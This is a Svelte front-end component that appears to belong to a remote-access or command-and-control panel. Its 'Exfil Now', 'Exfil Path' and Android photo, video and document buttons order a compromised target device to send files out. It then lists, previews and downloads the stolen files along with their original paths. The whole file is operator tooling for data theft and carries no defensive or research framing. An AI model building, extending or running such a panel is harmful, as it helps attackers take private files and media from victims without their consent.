<script>
  export let androidMediaDocId
  export let androidMediaLimit
  export let androidMediaPhotoId
  export let androidMediaVideoId
  export let currentPlatform
  export let deleteFile
  export let downloadExfilFile
  export let exfilByPath
  export let exfilContents
  export let exfilExpanded
  export let exfilPathInput
  export let fileExfilFiles
  export let lockedByOther
  export let selectedSid
  export let triggerCmd
  export let triggerFeedback
  import { api } from '../../lib/api.js'
  import { fmtTs, formatBytes } from '../../lib/utils.js'
</script>

      <div class="exfil-wrap">
        <div class="toolbar">
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('file_exfil')}>Exfil Now</button>
          {#if triggerFeedback['file_exfil']}<span class="ok-badge">sent</span>{/if}
          <span class="info-txt ml-auto">{fileExfilFiles.length} file(s) · {formatBytes(fileExfilFiles.reduce((a,f)=>a+f.size,0))}</span>
        </div>
        <div class="toolbar" style="border-top:none;padding-top:0">
          <input class="tg-input" type="text" bind:value={exfilPathInput}
            placeholder={currentPlatform === 'linux' ? '/home/user/file.txt' : currentPlatform === 'android' ? '/sdcard/file.txt' : 'C:\\path\\to\\file.ext'} style="flex:1;max-width:400px"
            on:keydown={e => { if (e.key === 'Enter') exfilByPath() }} />
          <button class="tbtn" disabled={!selectedSid || !exfilPathInput.trim() || lockedByOther} on:click={exfilByPath}>Exfil Path</button>
          {#if triggerFeedback['file_exfil_path']}<span class="ok-badge">sent</span>{/if}
        </div>
        {#if currentPlatform === 'android'}
        <div class="toolbar" style="flex-wrap:wrap;gap:0.4rem;margin-top:0.4rem">
          <span class="info-txt" style="font-size:0.7rem;text-transform:uppercase;letter-spacing:0.05em;opacity:0.6;width:100%">Photos</span>
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('list_photos')}>List</button>
          <input class="tg-input" type="number" bind:value={androidMediaLimit} placeholder="limit" style="width:70px;min-width:0" />
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('photo_thumbs', androidMediaLimit)}>Thumbnails</button>
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('exfil_all_photos', androidMediaLimit)}>Exfil All</button>
          {#if triggerFeedback['list_photos'] || triggerFeedback['exfil_all_photos']}<span class="ok-badge">sent</span>{/if}
        </div>
        <div class="toolbar" style="border-top:none;padding-top:0;flex-wrap:wrap;gap:0.4rem">
          <input class="tg-input" type="text" bind:value={androidMediaPhotoId} placeholder="photo ID (from list)" style="flex:1;max-width:260px" />
          <button class="tbtn" disabled={!selectedSid || !androidMediaPhotoId.trim() || lockedByOther}
            on:click={() => { triggerCmd('exfil_photo', androidMediaPhotoId.trim()); androidMediaPhotoId='' }}>Exfil Photo</button>
          {#if triggerFeedback['exfil_photo']}<span class="ok-badge">sent</span>{/if}
        </div>
        <div class="toolbar" style="flex-wrap:wrap;gap:0.4rem;margin-top:0.4rem">
          <span class="info-txt" style="font-size:0.7rem;text-transform:uppercase;letter-spacing:0.05em;opacity:0.6;width:100%">Videos</span>
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('list_videos')}>List</button>
          <input class="tg-input" type="text" bind:value={androidMediaVideoId} placeholder="video ID (from list)" style="flex:1;max-width:260px" />
          <button class="tbtn" disabled={!selectedSid || !androidMediaVideoId.trim() || lockedByOther}
            on:click={() => { triggerCmd('exfil_video', androidMediaVideoId.trim()); androidMediaVideoId='' }}>Exfil Video</button>
          {#if triggerFeedback['list_videos'] || triggerFeedback['exfil_video']}<span class="ok-badge">sent</span>{/if}
        </div>
        <div class="toolbar" style="flex-wrap:wrap;gap:0.4rem;margin-top:0.4rem">
          <span class="info-txt" style="font-size:0.7rem;text-transform:uppercase;letter-spacing:0.05em;opacity:0.6;width:100%">Documents</span>
          <button class="tbtn" disabled={!selectedSid || lockedByOther} on:click={() => triggerCmd('list_docs')}>List</button>
          <input class="tg-input" type="text" bind:value={androidMediaDocId} placeholder="doc ID (from list)" style="flex:1;max-width:260px" />
          <button class="tbtn" disabled={!selectedSid || !androidMediaDocId.trim() || lockedByOther}
            on:click={() => { triggerCmd('exfil_doc', androidMediaDocId.trim()); androidMediaDocId='' }}>Exfil Doc</button>
          {#if triggerFeedback['list_docs'] || triggerFeedback['exfil_doc']}<span class="ok-badge">sent</span>{/if}
        </div>
        <div style="border-top:1px solid var(--border);margin:0.5rem 0"></div>
        {/if}
        {#if fileExfilFiles.length === 0}
          <div class="empty-msg padded">No exfil'd files. Click Exfil Now to scan the target.</div>
        {:else}
          {#each fileExfilFiles as f}
            {@const ext = f.filename.split('.').pop().toLowerCase()}
            {@const isText = ['txt','csv','conf','config','log','ini','xml','json','bat','ps1','py','sh','yaml','yml','md'].includes(ext)}
            {@const orig = f.orig_path ? f.orig_path.replace(/\\/g,'/').split('/').pop() : f.filename}
            <div class="exfil-item">
              <div class="exfil-row">
                <span class="ext-badge">{ext.toUpperCase()}</span>
                <div class="exfil-info">
                  <span class="exfil-name">{orig}</span>
                  {#if f.orig_path}<span class="exfil-path">{f.orig_path}</span>{/if}
                </div>
                <span class="exfil-size">{formatBytes(f.size)}</span>
                <span class="exfil-ts">{fmtTs(f.ts)}</span>
                <div class="exfil-btns">
                  {#if isText}
                    <button class="icon-btn" on:click={async () => {
                      if (exfilExpanded[f.filename]) { exfilExpanded={...exfilExpanded,[f.filename]:false} }
                      else {
                        if (!exfilContents[f.filename]) {
                          const r = await api(`/api/exfil/file/${f.rel_path}`)
                          exfilContents={...exfilContents,[f.filename]:await r.text()}
                        }
                        exfilExpanded={...exfilExpanded,[f.filename]:true}
                      }
                    }}>{exfilExpanded[f.filename]?'▲':'▼'}</button>
                  {/if}
                  <button class="icon-btn" on:click={() => downloadExfilFile(f.rel_path, orig)}>↓</button>
                  <button class="del-btn-sm" on:click={() => deleteFile(f.rel_path)}>✕</button>
                </div>
              </div>
              {#if exfilExpanded[f.filename]}
                <pre class="tfile-body">{exfilContents[f.filename]}</pre>
              {/if}
            </div>
          {/each}
        {/if}
      </div>

<style>
  .toolbar {
    display: flex;
    align-items: center;
    gap: 0.5rem;
    padding: 0.5rem 0.75rem;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
    flex-wrap: wrap;
    background: var(--bg-2);
  }
  .text-file-wrap, .audio-wrap, .exfil-wrap, .payload-wrap, .load-wrap, .files-wrap, .remote-wrap {
    flex: 1; overflow-y: auto; display: flex; flex-direction: column
  }
  .tfile-body {
    padding: 0.7rem 0.9rem;
    font-family:var(--mono);
    font-size: 0.72rem;
    color: #6a9060;
    background: #020406;
    overflow-x: auto;
    max-height: 280px;
    overflow-y: auto;
    white-space: pre-wrap;
  }
  .exfil-item { border-bottom: 1px solid #1e1e1e }
  .exfil-row { display:flex; align-items:center; gap:8px; padding:0.45rem 0.75rem }
  .exfil-row:hover { background: var(--bg-2) }
  .ext-badge {
    background: var(--bg-3);
    border: 1px solid var(--border);
    color: var(--text-3);
    font-family: var(--mono);
    font-size: 0.6rem;
    font-weight: 700;
    padding: 2px 5px;
    border-radius: 3px;
    letter-spacing: 0.08em;
    flex-shrink: 0;
    width: 36px;
    text-align: center;
  }
  .exfil-info { flex:1; min-width:0 }
  .exfil-name { display:block; font-family:var(--mono); font-size:0.72rem; color:var(--text-2) }
  .exfil-path { display:block; font-family:var(--mono); font-size:0.62rem; color:var(--text-3); overflow:hidden; text-overflow:ellipsis; white-space:nowrap }
  .exfil-size { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); width:60px; text-align:right; flex-shrink:0 }
  .exfil-ts   { font-family:var(--mono); font-size:0.62rem; color:var(--text-3); width:130px; text-align:right; flex-shrink:0 }
  .exfil-btns { display:flex; gap:4px }


  .upload-lbl.disabled { opacity: 0.4; cursor: not-allowed }
</style>
